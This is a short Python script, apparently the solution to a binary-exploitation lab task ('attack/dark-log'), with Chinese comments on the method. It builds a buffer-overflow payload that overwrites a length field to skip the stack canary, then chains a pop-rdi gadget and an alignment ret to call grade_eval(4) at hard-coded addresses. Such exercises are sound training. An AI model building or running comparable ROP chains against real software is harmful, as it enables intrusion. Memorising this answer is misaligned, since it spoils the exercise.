#!/usr/bin/env python3
"""Task 7: build the payload for attack/dark-log (绕过栈金丝雀 Canary + ROP 传参)."""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

GRADE_EVAL   = 0x401677
POP_RDI_RET  = 0x4018a3   # 4018a3: 5f c3  pop rdi; ret（csu pop r15 尾字节 5f 拼接）
RET          = 0x4018a4   # 4018a4: c3     纯 ret，校准栈 16 字节对齐
LEN_OVERRIDE = 0xA0

# expr 前 128 字节：memcpy 时被搬到 rbp+0（saved rbp / 返回地址区）
expr  = b"\x00" * 8            # [0:8]   saved rbp（任意）
expr += p64(POP_RDI_RET)       # [8:16]  返回地址1 -> pop rdi; ret
expr += p64(4)                 # [16:24] 弹出 -> rdi = 4 (grade)
expr += p64(RET)              # [24:32] 纯 ret，校准栈对齐
expr += p64(GRADE_EVAL)        # [32:40] 返回地址2 -> grade_eval(4)
expr += b"D" * (128 - 40)     # [40:127] 填充

logmsg = b"E" * 128            # logMsg 区（偏移 128~255）
len_field = p32(LEN_OVERRIDE)  # len（偏移 256~259），不碰 canary

payload = expr + logmsg + len_field
sys.stdout.buffer.write(payload)
